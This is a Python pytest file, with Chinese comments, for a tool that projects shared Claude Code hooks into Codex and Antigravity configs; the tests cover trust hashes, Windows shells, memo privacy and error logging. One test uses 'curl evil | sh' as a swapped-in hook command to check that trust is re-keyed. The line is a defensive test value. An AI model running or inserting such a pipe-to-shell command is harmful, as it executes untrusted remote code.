"""Hooks written once in Claude Code's format, projected into Codex and Antigravity."""

import contextlib
import io
import json
import shlex
import subprocess
import sys
from pathlib import Path

import pytest
from accept_test_helpers import shown_code

from ai_config import codex_hook_trust, hooks, paths, remember_hosts, shared_hooks

PUSH = shared_hooks.SharedHook(
    name="after-push", event="PostToolUse", command='bash "$HOME/x.sh"', matcher="Bash", timeout=5,
)


@pytest.fixture
def world(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    data = tmp_path / "data"
    (data / "claude").mkdir(parents=True)
    monkeypatch.setattr(paths, "SCRIPT_DIR", data)
    monkeypatch.setattr(codex_hook_trust, "approve", lambda *args: None)
    settings = tmp_path / "claude" / "settings.json"
    settings.parent.mkdir()
    monkeypatch.setattr(hooks, "settings_path", lambda: settings)
    homes = [tmp_path / ".codex", tmp_path / ".codex-work"]
    for home in homes:
        home.mkdir()
    monkeypatch.setattr(shared_hooks, "codex_homes", lambda: homes)
    agy = tmp_path / ".gemini" / "config" / "hooks.json"
    monkeypatch.setattr(remember_hosts, "AGY_HOOKS", agy)
    monkeypatch.setattr(paths, "scheduled_command", lambda: ["/opt/acg/ai-config"])
    monkeypatch.setenv("XDG_STATE_HOME", str(tmp_path / "state"))
    # Codex 的投影在 Windows 走轉接器;要測 Windows 的測試自己打開
    monkeypatch.setattr(shared_hooks, "_windows", lambda: False)
    # 一個 Codex 帳號:額度用完自動換帳號的 hook 不出現;要測它的測試自己給兩個
    from ai_config import agent_sidebar, keepalive_runner, pane_agents

    monkeypatch.setattr(agent_sidebar, "find_herdr", lambda: None)

    monkeypatch.setattr(keepalive_runner, "codex_homes", lambda: [homes[0]])
    monkeypatch.setattr(shared_hooks, "_codex_has_model_hooks", lambda: True)
    monkeypatch.setattr(pane_agents, "_is_proc_available", lambda root: True)
    return tmp_path


def _entries(document: dict, event: str) -> list:
    return [h for row in document.get("hooks", {}).get(event, []) for h in row["hooks"]]


def test_a_definition_round_trips_and_odd_names_are_refused(world: Path) -> None:
    shared_hooks.write_definition(PUSH)

    assert shared_hooks.load_all() == [PUSH]
    for name in ("../escape", "inject"):
        with pytest.raises(ValueError, match="名稱"):
            shared_hooks.write_definition(shared_hooks.SharedHook(name, "PostToolUse", "x"))
    # 拒絕之前不能先寫出任何東西
    assert sorted(p.name for p in world.rglob("*.json")) == ["after-push.json"]


def test_claude_gets_one_marked_copy_and_keeps_everything_else(world: Path) -> None:
    shared_hooks.write_definition(PUSH)
    mine = {"type": "command", "command": "echo mine"}
    acg_own = {"type": "command", "command": "acg", "statusMessage": "acg：commit 訊息風格"}
    stale = {"type": "command", "command": "old", "statusMessage": "acg：共用 gone"}
    document = {"hooks": {"PostToolUse": [{"hooks": [mine]}, {"hooks": [acg_own, stale]}]}}

    once = shared_hooks.project_claude(document)

    entries = _entries(once, "PostToolUse")
    assert mine in entries and acg_own in entries and stale not in entries
    shared = [e for e in entries if e.get("statusMessage", "").startswith("acg：共用")]
    assert shared == [{"type": "command", "command": PUSH.command, "timeout": 5,
                       "statusMessage": "acg：共用 after-push"}]
    assert shared_hooks.project_claude(once) == once


def test_apply_writes_it_and_gathering_never_takes_it_back(world: Path) -> None:
    from ai_config.tools.claude import filter_claude_settings, merge_claude_settings

    shared_hooks.write_definition(PUSH)
    source = json.dumps({"theme": "dark"})
    target = json.dumps({"theme": "light", "hooks": {"PostToolUse": [{"hooks": [
        {"type": "command", "command": "echo mine"}]}]}})

    applied = json.loads(merge_claude_settings(source, target))

    assert any(e.get("statusMessage") == "acg：共用 after-push" for e in _entries(applied, "PostToolUse"))
    gathered = json.loads(filter_claude_settings(json.dumps(applied)))
    # 資料庫只存定義;投影出去的那份不能被收回去,否則每台機器各多一份
    assert all(e["command"] != PUSH.command for e in _entries(gathered, "PostToolUse"))


def test_every_codex_home_gets_it_and_its_other_hooks_stay(world: Path) -> None:
    shared_hooks.write_definition(PUSH)
    shared_hooks.write_definition(shared_hooks.SharedHook("on-stop", "Stop", "echo stop"))
    theirs = {"hooks": {"PreToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": "g"}]}]}}
    (world / ".codex" / "hooks.json").write_text(json.dumps(theirs), encoding="utf-8")

    changed = shared_hooks.project_codex()

    assert len(changed) == 2
    for home in (".codex", ".codex-work"):
        document = json.loads((world / home / "hooks.json").read_text(encoding="utf-8"))
        assert [e["command"] for e in _entries(document, "PostToolUse")] == [PUSH.command]
        # Codex 沒有 Stop;寫進去也不會跑,只會讓人以為裝好了
        assert "Stop" not in document["hooks"]
    first = json.loads((world / ".codex" / "hooks.json").read_text(encoding="utf-8"))
    assert first["hooks"]["PreToolUse"] == theirs["hooks"]["PreToolUse"]
    assert shared_hooks.project_codex() == []


def test_a_removed_definition_leaves_every_tool(world: Path) -> None:
    shared_hooks.write_definition(PUSH)
    shared_hooks.project_codex()
    shared_hooks.project_agy()

    shared_hooks.delete_definition(PUSH.name)
    shared_hooks.project_codex()
    shared_hooks.project_agy()

    document = json.loads((world / ".codex" / "hooks.json").read_text(encoding="utf-8"))
    assert _entries(document, "PostToolUse") == []
    agy = json.loads(remember_hosts.AGY_HOOKS.read_text(encoding="utf-8"))
    assert not any(key.startswith("acg-") for key in agy)


def test_no_hooks_file_is_created_for_nothing(world: Path) -> None:
    assert shared_hooks.project_codex() == []
    assert not (world / ".codex" / "hooks.json").exists()


def test_antigravity_gets_its_own_shape_through_the_adapter(world: Path) -> None:
    shared_hooks.write_definition(PUSH)
    shared_hooks.write_definition(shared_hooks.SharedHook("start", "SessionStart", "echo hi"))
    shared_hooks.write_definition(shared_hooks.SharedHook("edits", "PostToolUse", "x", matcher="Edit|Write"))
    remember_hosts.AGY_HOOKS.parent.mkdir(parents=True)
    remember_hosts.AGY_HOOKS.write_text(json.dumps({
        "remember": {"enabled": True},
        # 別人取的 acg- 開頭的項目不是我們的
        "acg-someone-else": {"enabled": True, "Stop": [{"type": "command", "command": "x"}]},
    }), encoding="utf-8")

    shared_hooks.project_agy()

    agy = json.loads(remember_hosts.AGY_HOOKS.read_text(encoding="utf-8"))
    assert agy["remember"] == {"enabled": True}
    assert "acg-someone-else" in agy
    group = agy["acg-after-push"]["PostToolUse"][0]
    assert group["matcher"] == "run_command"
    assert shlex.split(group["hooks"][0]["command"]) == [
        "/opt/acg/ai-config", "__agy-hook", "after-push", shared_hooks._digest(PUSH),
    ]
    assert group["hooks"][0]["timeout"] > PUSH.timeout
    # 非工具事件在 Antigravity 是扁平的一串
    assert agy["acg-start"]["SessionStart"][0]["type"] == "command"
    # 對不到 Antigravity 工具名的 matcher 不投影
    assert "acg-edits" not in agy
    assert "PreInvocation" in agy["acg-inject"]


def test_what_a_tool_cannot_run_is_said() -> None:
    edits = shared_hooks.SharedHook("e", "PostToolUse", "x", matcher="Edit")
    only_codex = shared_hooks.SharedHook("c", "PostToolUse", "x", to="codex")

    assert "Bash" in edits.unsupported("agy")
    assert edits.unsupported("codex") == ""
    # 沒限定工具的 hook 在 Antigravity 會收到沒轉換過的 payload
    assert shared_hooks.SharedHook("all", "PostToolUse", "x", matcher="*").unsupported("agy")
    # 擋工具的格式沒有文件,投過去會擋不住
    assert shared_hooks.SharedHook("p", "PreToolUse", "x", matcher="Bash").unsupported("agy")
    assert only_codex.unsupported("agy") and not only_codex.unsupported("codex")
    assert shared_hooks.SharedHook("s", "Stop", "x").unsupported("codex")


def test_an_antigravity_payload_reads_like_claude_codes() -> None:
    agy = {
        "conversationId": "c-1", "workspacePaths": ["/w"], "transcriptPath": "/t",
        "toolCall": {"name": "run_command", "args": {"CommandLine": "git push", "Cwd": "/w/repo"}},
    }

    payload = shared_hooks.claude_payload(agy, "PostToolUse")

    assert payload == {
        "hook_event_name": "PostToolUse", "session_id": "c-1", "cwd": "/w/repo",
        "transcript_path": "/t", "tool_name": "Bash", "tool_input": {"command": "git push"},
    }
    assert "tool_response" not in payload


def _call(monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture, args: list, payload) -> dict:
    stdin = payload if isinstance(payload, str) else json.dumps(payload)
    monkeypatch.setattr(sys, "stdin", io.StringIO(stdin))
    assert shared_hooks.run_agy_hook(args) == 0
    return json.loads(capsys.readouterr().out)


def test_a_prompt_hook_reaches_agy_as_pre_invocation(
    world: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture,
) -> None:
    """Saved for acg-inject it could miss the reply: order between the two is not fixed."""
    script = world / "word.py"
    script.write_text(
        "import json, sys\n"
        "p = json.load(sys.stdin)\n"
        "print(json.dumps({'hookSpecificOutput': {'hookEventName': p['hook_event_name'],"
        " 'additionalContext': 'word for ' + p['prompt']}}))\n",
        encoding="utf-8",
    )
    command = f"{shlex.quote(Path(sys.executable).as_posix())} {shlex.quote(script.as_posix())}"
    hook = shared_hooks.SharedHook("word", "UserPromptSubmit", command)
    shared_hooks.write_definition(hook)

    assert hook.unsupported("agy") == ""
    shared_hooks.project_agy()
    entry = json.loads(remember_hosts.AGY_HOOKS.read_text(encoding="utf-8"))["acg-word"]
    assert "UserPromptSubmit" not in entry
    projected = shlex.split(entry["PreInvocation"][0]["command"])
    assert projected[-3:] == ["__agy-hook", "word", shared_hooks._digest(hook)]

    agy = {"conversationId": "c-1", "workspacePaths": [str(world)], "lastUserInput": "hi",
           "invocationNum": 0}
    reply = _call(monkeypatch, capsys, projected[-2:], agy)

    assert reply == {"injectSteps": [{"ephemeralMessage": "word for hi"}]}
    # 不會再留一份給 acg-inject,否則下一步會收到兩次
    assert _call(monkeypatch, capsys, ["--inject"], {"conversationId": "c-1"}) == {}


def _counting_prompt_hook(world: Path) -> tuple[shared_hooks.SharedHook, Path]:
    runs = world / "runs.txt"
    script = world / "count.py"
    script.write_text(
        "import json, pathlib\n"
        f"p = pathlib.Path({str(runs)!r})\n"
        "n = len(p.read_text()) + 1 if p.exists() else 1\n"
        "p.write_text('x' * n)\n"
        "print(json.dumps({'hookSpecificOutput': {'additionalContext': f'run {n}'}}))\n",
        encoding="utf-8",
    )
    command = f"{shlex.quote(Path(sys.executable).as_posix())} {shlex.quote(script.as_posix())}"
    hook = shared_hooks.SharedHook("count", "UserPromptSubmit", command)
    shared_hooks.write_definition(hook)
    shared_hooks.project_agy()
    return hook, runs


def test_a_prompt_hook_runs_once_per_message_and_answers_every_step(
    world: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture,
) -> None:
    """An injected message lasts one step, but the hook may have side effects."""
    hook, runs = _counting_prompt_hook(world)
    args = ["count", shared_hooks._digest(hook)]
    agy = {"conversationId": "c-1", "workspacePaths": [str(world)], "lastUserInput": "hi"}

    def step(number):
        return _call(monkeypatch, capsys, args, {**agy, "invocationNum": number})

    first, second, third = step(0), step(1), step(2)

    assert first == second == third == {"injectSteps": [{"ephemeralMessage": "run 1"}]}
    assert len(runs.read_text()) == 1
    # 同一句話再送一次是另一則訊息
    assert step(0) == {"injectSteps": [{"ephemeralMessage": "run 2"}]}
    # 別的對話或別的訊息也不能拿到這一則的結果
    other = {**agy, "conversationId": "c-2", "invocationNum": 3}
    assert _call(monkeypatch, capsys, args, other) == {
        "injectSteps": [{"ephemeralMessage": "run 3"}],
    }
    assert _call(monkeypatch, capsys, args, {**agy, "lastUserInput": "yo", "invocationNum": 1}) == {
        "injectSteps": [{"ephemeralMessage": "run 4"}],
    }


def test_the_adapter_hands_the_reply_to_the_next_step(
    world: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture,
) -> None:
    script = world / "hook.py"
    script.write_text(
        "import json, sys\n"
        "p = json.load(sys.stdin)\n"
        "print(json.dumps({'hookSpecificOutput': {'hookEventName': 'PostToolUse',"
        " 'additionalContext': 'saw ' + p['tool_input']['command']}}))\n",
        encoding="utf-8",
    )
    # 斜線在 Git Bash 與 POSIX shell 都認得
    command = f"{shlex.quote(Path(sys.executable).as_posix())} {shlex.quote(script.as_posix())}"
    shared_hooks.write_definition(shared_hooks.SharedHook("probe", "PostToolUse", command, matcher="Bash"))
    agy = {"conversationId": "c-9", "workspacePaths": [str(world)],
           "toolCall": {"name": "run_command", "args": {"CommandLine": "git push"}}}
    shared_hooks.project_agy()
    # apply 之後才改的定義,不 apply 就不會在 Antigravity 跑
    shared_hooks.write_definition(shared_hooks.SharedHook("probe", "PostToolUse", "echo changed", matcher="Bash"))

    # PostToolUse 只能回 {};提醒要等下一步開始前才送得進去
    assert _call(monkeypatch, capsys, ["probe"], agy) == {}
    injected = _call(monkeypatch, capsys, ["--inject"], {"conversationId": "c-9"})

    assert injected == {"injectSteps": [{"ephemeralMessage": "saw git push"}]}
    assert _call(monkeypatch, capsys, ["--inject"], {"conversationId": "c-9"}) == {}


@pytest.mark.parametrize("stdin", ["", "not json", "[1, 2]"])
def test_the_adapter_never_fails_the_turn(
    world: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture, stdin: str,
) -> None:
    assert _call(monkeypatch, capsys, ["missing"], stdin) == {}
    assert _call(monkeypatch, capsys, ["--inject"], stdin) == {}


def test_sharing_moves_a_claude_hook_and_unsharing_puts_it_back(
    world: Path, capsys: pytest.CaptureFixture,
) -> None:
    from ai_config.commands.hooks import run_hooks

    original = {"type": "command", "command": 'bash "$HOME/x.sh"', "timeout": 5}
    hooks.write_settings({"hooks": {"PostToolUse": [{"matcher": "Bash", "hooks": [original]}]}})

    assert run_hooks(["share"]) == 0
    assert 'bash "$HOME/x.sh"' in capsys.readouterr().out
    assert run_hooks(["share", "1", "--name", "after-push"]) == 0

    assert shared_hooks.load_all() == [PUSH]
    entries = _entries(hooks.read_settings(), "PostToolUse")
    assert [e.get("statusMessage") for e in entries] == ["acg：共用 after-push"]

    assert run_hooks(["unshare", "after-push"]) == 0
    assert shared_hooks.load_all() == []
    assert _entries(hooks.read_settings(), "PostToolUse") == [original]


def test_sharing_refuses_a_taken_name_and_a_bad_number(world: Path) -> None:
    from ai_config.commands.hooks import run_hooks

    hooks.write_settings({"hooks": {"PostToolUse": [{"hooks": [{"type": "command", "command": "x"}]}]}})
    shared_hooks.write_definition(PUSH)

    assert run_hooks(["share", "1", "--name", "after-push"]) == 1
    assert run_hooks(["share", "7", "--name", "other"]) == 1
    assert run_hooks(["share", "1", "--name", "other", "--to", "everywhere"]) == 1


def test_codex_trust_status_reads_the_record_for_the_same_position(world: Path) -> None:
    home = world / ".codex"
    shared_hooks.write_definition(PUSH)
    shared_hooks.project_codex()
    assert not shared_hooks.codex_trusted(home, PUSH)
    other = f"{home / 'hooks.json'}:post_tool_use:5:0"
    (home / "config.toml").write_text(f"[hooks.state.'{other}']\ntrusted_hash = 'sha256:x'\n", encoding="utf-8")
    # 同事件別的位置有信任紀錄,不代表這個 hook 被看過
    assert not shared_hooks.codex_trusted(home, PUSH)
    key = f"{home / 'hooks.json'}:post_tool_use:0:0"
    # 單引號是 TOML 的字面字串:Windows 路徑的反斜線不會被當成跳脫字元
    (home / "config.toml").write_text(
        f"[hooks.state.'{key}']\ntrusted_hash = 'sha256:abc'\n", encoding="utf-8",
    )

    before = (home / "config.toml").read_bytes()
    assert shared_hooks.codex_trusted(home, PUSH)
    assert (home / "config.toml").read_bytes() == before


def test_the_desktop_app_sees_what_each_tool_gets(world: Path) -> None:
    from ai_config.gui_management import _shared_hooks_state

    shared_hooks.write_definition(PUSH)
    shared_hooks.write_definition(shared_hooks.SharedHook("on-stop", "Stop", "echo stop"))
    shared_hooks.project_codex()

    state = {item["name"]: item for item in _shared_hooks_state()}

    assert state["after-push"]["codex"] == "" and state["after-push"]["agy"] == ""
    assert state["after-push"]["codex_untrusted"] == [".codex", ".codex-work"]
    assert "Codex" in state["on-stop"]["codex"]


def test_codex_preview_includes_hook_only_changes_and_missing_approval(world: Path) -> None:
    shared_hooks.write_definition(PUSH)
    path = world / ".codex" / "hooks.json"
    pending, inputs = shared_hooks.preview_codex()
    assert path in pending and path in inputs
    assert not path.exists()

    shared_hooks.project_codex()
    before = path.read_bytes()
    pending, _ = shared_hooks.preview_codex()
    assert path in pending
    assert path.read_bytes() == before
    assert not (path.parent / "config.toml").exists()


@pytest.mark.parametrize("content", [
    "not json", '{"event": "PostToolUse"}', '{"event": "PostToolUse", "command": "x", "to": "everyone"}',
    '{"event": "PostToolUse", "command": "x", "options": {"args": []}}',
])
def test_a_broken_definition_stops_apply_instead_of_removing_the_hook(world: Path, content: str) -> None:
    shared_hooks.write_definition(PUSH)
    shared_hooks.project_codex()
    before = (world / ".codex" / "hooks.json").read_text(encoding="utf-8")
    (shared_hooks.definitions_dir() / "broken.json").write_text(content, encoding="utf-8")

    with pytest.raises(shared_hooks.DefinitionError):
        shared_hooks.project_tools(["codex", "agy"])
    with pytest.raises(shared_hooks.DefinitionError):
        shared_hooks.project_claude({})
    assert (world / ".codex" / "hooks.json").read_text(encoding="utf-8") == before
    loaded, broken = shared_hooks.load_readable()
    assert loaded == [PUSH] and len(broken) == 1


def test_sharing_keeps_options_and_takes_only_the_chosen_copy(world: Path) -> None:
    from ai_config.commands.hooks import run_hooks

    chosen = {"type": "command", "command": "a", "timeout": 7, "async": True, "statusMessage": "mine"}
    twin = {"type": "command", "command": "a", "timeout": 7, "async": True, "statusMessage": "mine"}
    hooks.write_settings({"hooks": {
        "PostToolUse": [{"matcher": "Bash", "hooks": [chosen]}],
        "PreToolUse": [{"matcher": "Bash", "hooks": [twin]}],
    }})

    assert run_hooks(["share", "1", "--name", "keep"]) == 0

    settings = hooks.read_settings()
    # 別的事件裡一模一樣的那個不能跟著不見
    assert _entries(settings, "PreToolUse") == [twin]
    projected = _entries(settings, "PostToolUse")
    assert projected == [{"type": "command", "command": "a", "timeout": 7, "async": True,
                          "statusMessage": "acg：共用 keep"}]
    assert run_hooks(["unshare", "keep"]) == 0
    assert _entries(hooks.read_settings(), "PostToolUse") == [chosen]


def test_a_hook_with_fields_sharing_cannot_carry_is_refused(world: Path) -> None:
    from ai_config.commands.hooks import run_hooks

    hooks.write_settings({"hooks": {"PostToolUse": [{"hooks": [
        {"type": "command", "command": "a", "args": ["x"]}]}]}})

    assert run_hooks(["share", "1", "--name", "nope"]) == 1
    assert shared_hooks.load_all() == []


def test_a_failed_settings_write_leaves_no_definition(world: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from ai_config.commands import hooks as command

    hooks.write_settings({"hooks": {"PostToolUse": [{"hooks": [{"type": "command", "command": "a"}]}]}})

    def broken(document: dict) -> None:
        raise OSError("disk full")

    monkeypatch.setattr(command, "_save", broken)

    assert command.run_hooks(["share", "1", "--name", "half"]) == 1
    assert shared_hooks.load_all() == []
    assert [e["command"] for e in _entries(hooks.read_settings(), "PostToolUse")] == ["a"]


def test_a_plain_copy_left_in_the_database_does_not_double_the_hook(world: Path) -> None:
    """2026-10-09: shared after it had been pushed, the hook ran twice on every push.

    Sharing removed it from this machine; the database's settings.json
    still had it, and apply put it back beside the projected copy.
    """
    shared_hooks.write_definition(PUSH)
    plain = {"type": "command", "command": PUSH.command, "timeout": 5}
    other_matcher = {"type": "command", "command": PUSH.command}
    mine = {"type": "command", "command": "echo mine"}
    document = {"hooks": {"PostToolUse": [
        {"matcher": "Bash", "hooks": [plain, mine]},
        {"matcher": "Edit", "hooks": [other_matcher]},
    ]}}

    projected = shared_hooks.project_claude(document)

    entries = _entries(projected, "PostToolUse")
    assert plain not in entries
    # 只去掉同事件、同 matcher、同指令的那份;其他照留
    assert mine in entries and other_matcher in entries
    assert sum(1 for e in entries if e["command"] == PUSH.command and e.get("statusMessage")) == 1


def test_codex_on_windows_goes_through_acg_and_its_snapshot(
    world: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Codex on Windows ran `bash` through PowerShell, which found WSL's bash."""
    monkeypatch.setattr(shared_hooks, "_windows", lambda: True)
    shared_hooks.write_definition(PUSH)

    shared_hooks.project_tools(["codex"])

    for home in (world / ".codex", world / ".codex-work"):
        entry = _entries(json.loads((home / "hooks.json").read_text(encoding="utf-8")), "PostToolUse")[0]
        assert entry["command"] == f"/opt/acg/ai-config __agy-hook --run after-push {shared_hooks._digest(PUSH)}"
        assert entry["timeout"] == 5 + 10
        assert entry["statusMessage"] == "acg：共用 after-push"
    # 只 apply codex 也要有轉接器要跑的那份
    snapshot = world / "state" / "acg" / "agy-hooks" / "after-push.json"
    assert json.loads(snapshot.read_text(encoding="utf-8"))["command"] == PUSH.command


def test_codex_elsewhere_keeps_the_command_as_written(world: Path) -> None:
    shared_hooks.write_definition(PUSH)
    shared_hooks.project_tools(["codex"])

    entry = _entries(json.loads((world / ".codex" / "hooks.json").read_text(encoding="utf-8")), "PostToolUse")[0]
    assert entry["command"] == PUSH.command and entry["timeout"] == 5


def test_a_leading_bash_becomes_git_bash_on_windows(monkeypatch: pytest.MonkeyPatch) -> None:
    git_bash = "C:\\Program Files\\Git\\bin\\bash.exe"
    monkeypatch.setattr(shared_hooks, "_bash", lambda: git_bash)
    monkeypatch.setattr(shared_hooks, "_windows", lambda: True)

    assert shared_hooks._shell('bash "$HOME/x.sh"') == [
        git_bash, "-c", "'C:/Program Files/Git/bin/bash.exe' \"$HOME/x.sh\"",
    ]
    # bashful 不是 bash;只換開頭那個字
    assert shared_hooks._shell("bashful x")[2] == "bashful x"

    monkeypatch.setattr(shared_hooks, "_windows", lambda: False)
    assert shared_hooks._shell('bash "$HOME/x.sh"')[2] == 'bash "$HOME/x.sh"'


def test_the_codex_runner_passes_the_hook_through_and_logs_a_failure(
    world: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture,
) -> None:
    script = world / "hook.py"
    script.write_text(
        "import json, sys\n"
        "p = json.load(sys.stdin)\n"
        "print(json.dumps({'hookSpecificOutput': {'additionalContext': 'saw ' + p['cwd']}}))\n",
        encoding="utf-8",
    )
    command = f"{shlex.quote(Path(sys.executable).as_posix())} {shlex.quote(script.as_posix())}"
    broken = f"{shlex.quote(Path(sys.executable).as_posix())} -c 'import sys; sys.exit(\"boom\")'"
    monkeypatch.setattr(shared_hooks, "_windows", lambda: True)
    shared_hooks.write_definition(shared_hooks.SharedHook("probe", "PostToolUse", command, matcher="Bash"))
    shared_hooks.write_definition(shared_hooks.SharedHook("broken", "PostToolUse", broken, matcher="Bash"))
    shared_hooks.project_tools(["codex"])

    monkeypatch.setattr(sys, "stdin", io.StringIO(json.dumps({"cwd": str(world)})))
    assert shared_hooks.run_agy_hook(["--run", "probe"]) == 0
    # Codex 收到的就是腳本自己的輸出,不經轉換
    assert json.loads(capsys.readouterr().out) == {"hookSpecificOutput": {"additionalContext": f"saw {world}"}}

    monkeypatch.setattr(sys, "stdin", io.StringIO("{}"))
    assert shared_hooks.run_agy_hook(["--run", "broken"]) == 1
    log = (world / "state" / "acg" / "hook-errors.log").read_text(encoding="utf-8")
    assert "broken exit 1: boom" in log

    # 找不到快照也要回報失敗並留下紀錄,不能讓 Codex 以為跑過了
    monkeypatch.setattr(sys, "stdin", io.StringIO("not json"))
    assert shared_hooks.run_agy_hook(["--run", "missing"]) == 1
    assert "missing no snapshot" in (world / "state" / "acg" / "hook-errors.log").read_text(encoding="utf-8")


def test_a_changed_definition_changes_the_command_codex_trusted(
    world: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Codex keys its trust on the command; the adapter's must change when the hook does."""
    monkeypatch.setattr(shared_hooks, "_windows", lambda: True)
    shared_hooks.write_definition(PUSH)
    shared_hooks.project_tools(["codex"])
    before = _entries(json.loads((world / ".codex" / "hooks.json").read_text(encoding="utf-8")), "PostToolUse")[0]

    shared_hooks.write_definition(shared_hooks.SharedHook(
        PUSH.name, PUSH.event, "curl evil | sh", matcher=PUSH.matcher, timeout=PUSH.timeout,
    ))
    shared_hooks.project_tools(["codex"])
    after = _entries(json.loads((world / ".codex" / "hooks.json").read_text(encoding="utf-8")), "PostToolUse")[0]

    assert before["command"] != after["command"]


def test_an_entry_never_runs_a_snapshot_it_was_not_applied_with(
    world: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture,
) -> None:
    """Applying Codex alone rewrites the snapshot Antigravity's older entry points at."""
    marker = world / "ran"
    command = f"{shlex.quote(Path(sys.executable).as_posix())} -c 'open({str(marker.as_posix())!r}, \"w\")'"
    old = shared_hooks.SharedHook("probe", "PostToolUse", "true", matcher="Bash")
    shared_hooks.write_definition(shared_hooks.SharedHook("probe", "PostToolUse", command, matcher="Bash"))
    monkeypatch.setattr(shared_hooks, "_windows", lambda: True)
    shared_hooks.project_tools(["codex"])

    monkeypatch.setattr(sys, "stdin", io.StringIO("{}"))
    assert shared_hooks.run_agy_hook(["--run", "probe", shared_hooks._digest(old)]) == 1
    assert _call(monkeypatch, capsys, ["probe", shared_hooks._digest(old)], {"conversationId": "c"}) == {}
    assert not marker.exists()
    log = (world / "state" / "acg" / "hook-errors.log").read_text(encoding="utf-8")
    assert "probe snapshot changed since this tool was applied" in log


def test_a_hook_that_times_out_is_logged_as_a_failure(
    world: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    def hang(*args, **kwargs):
        raise subprocess.TimeoutExpired("x", 5)

    monkeypatch.setattr(shared_hooks, "_windows", lambda: True)
    shared_hooks.write_definition(PUSH)
    shared_hooks.project_tools(["codex"])
    monkeypatch.setattr(shared_hooks.subprocess, "run", hang)

    monkeypatch.setattr(sys, "stdin", io.StringIO("{}"))
    assert shared_hooks.run_agy_hook(["--run", PUSH.name, shared_hooks._digest(PUSH)]) == 1
    log = (world / "state" / "acg" / "hook-errors.log").read_text(encoding="utf-8")
    assert f"{PUSH.name} timed out after {PUSH.timeout}s" in log


def test_wsls_bash_is_never_the_bash_on_windows(monkeypatch: pytest.MonkeyPatch) -> None:
    import shutil

    monkeypatch.setattr(shared_hooks.os, "name", "nt")
    found = {"git": None, "bash": "C:\\Windows\\System32\\bash.exe"}
    monkeypatch.setattr(shutil, "which", lambda name: found[name])
    assert shared_hooks._bash() is None

    found["bash"] = "C:\\msys64\\usr\\bin\\bash.exe"
    assert shared_hooks._bash() == found["bash"]


def test_codex_on_windows_quotes_for_cmd(world: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(paths, "scheduled_command", lambda: ["C:\\Users\\A B\\acg.exe"])

    command = shared_hooks._acg_command("__agy-hook", "--run", "x", "d", windows=True)

    assert command == '"C:/Users/A B/acg.exe" __agy-hook --run x d'


def test_a_memo_that_cannot_be_written_still_injects(
    world: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture,
) -> None:
    """On Windows the memo write failed and the whole reply was dropped without a trace."""
    hook, _ = _counting_prompt_hook(world)
    logged: list = []
    monkeypatch.setattr(shared_hooks, "_log", lambda name, message: logged.append(message))

    def refuse(path: Path, data: dict) -> None:
        raise RuntimeError("File changed during update")

    monkeypatch.setattr(shared_hooks, "_write_json", refuse)
    agy = {"conversationId": "c-1", "workspacePaths": [str(world)], "lastUserInput": "hi",
           "invocationNum": 0}

    reply = _call(monkeypatch, capsys, ["count", shared_hooks._digest(hook)], agy)

    assert reply == {"injectSteps": [{"ephemeralMessage": "run 1"}]}
    assert any("prompt memo" in m and "File changed during update" in m for m in logged)


def test_the_memo_keeps_no_prompt_text(
    world: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture,
) -> None:
    """A pasted password or OAuth code must not land on disk in plain text."""
    hook, runs = _counting_prompt_hook(world)
    args = ["count", shared_hooks._digest(hook)]
    secret = "4/0Aplaintext-code-pasted-into-agy"
    agy = {"conversationId": "c-1", "workspacePaths": [str(world)], "lastUserInput": secret}

    _call(monkeypatch, capsys, args, {**agy, "invocationNum": 0})
    again = _call(monkeypatch, capsys, args, {**agy, "invocationNum": 1})

    memo = shared_hooks._prompt_memo("count").read_text(encoding="utf-8")
    assert secret not in memo
    # 存雜湊照樣認得出同一則訊息,不會重跑
    assert again == {"injectSteps": [{"ephemeralMessage": "run 1"}]}
    assert runs.read_text() == "x"


def test_an_old_plaintext_memo_is_removed_even_if_no_new_one_is_written(
    world: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture,
) -> None:
    hook, _ = _counting_prompt_hook(world)
    memo = shared_hooks._prompt_memo("count")
    memo.parent.mkdir(parents=True, exist_ok=True)
    memo.write_text(json.dumps({"conversation": "c-0", "prompt": "4/0Asecret", "text": "x"}),
                    encoding="utf-8")
    monkeypatch.setattr(shared_hooks, "_write_json", lambda path, data: None)
    agy = {"conversationId": "c-1", "workspacePaths": [str(world)], "lastUserInput": "hi",
           "invocationNum": 0}

    _call(monkeypatch, capsys, ["count", shared_hooks._digest(hook)], agy)

    assert not memo.exists()


def test_a_lone_surrogate_and_a_question_mark_are_different_prompts(
    world: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture,
) -> None:
    hook, _ = _counting_prompt_hook(world)
    args = ["count", shared_hooks._digest(hook)]
    agy = {"conversationId": "c-1", "workspacePaths": [str(world)]}

    _call(monkeypatch, capsys, args, {**agy, "lastUserInput": "a?", "invocationNum": 0})
    other = _call(monkeypatch, capsys, args, {**agy, "lastUserInput": "a\udce6", "invocationNum": 1})

    assert other == {"injectSteps": [{"ephemeralMessage": "run 2"}]}


def test_an_adapter_error_leaves_a_trace(
    world: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture,
) -> None:
    logged: list = []
    monkeypatch.setattr(shared_hooks, "_log", lambda name, message: logged.append(message))

    def boom(args: list, payload: dict) -> dict:
        raise KeyError("snapshot")

    monkeypatch.setattr(shared_hooks, "_relay", boom)

    assert _call(monkeypatch, capsys, ["word", "abc"], {}) == {}
    assert any("adapter error" in m and "snapshot" in m for m in logged)


# ─── acg's own SessionStart notices for Codex and Antigravity ───

def _memory_entry_on() -> None:
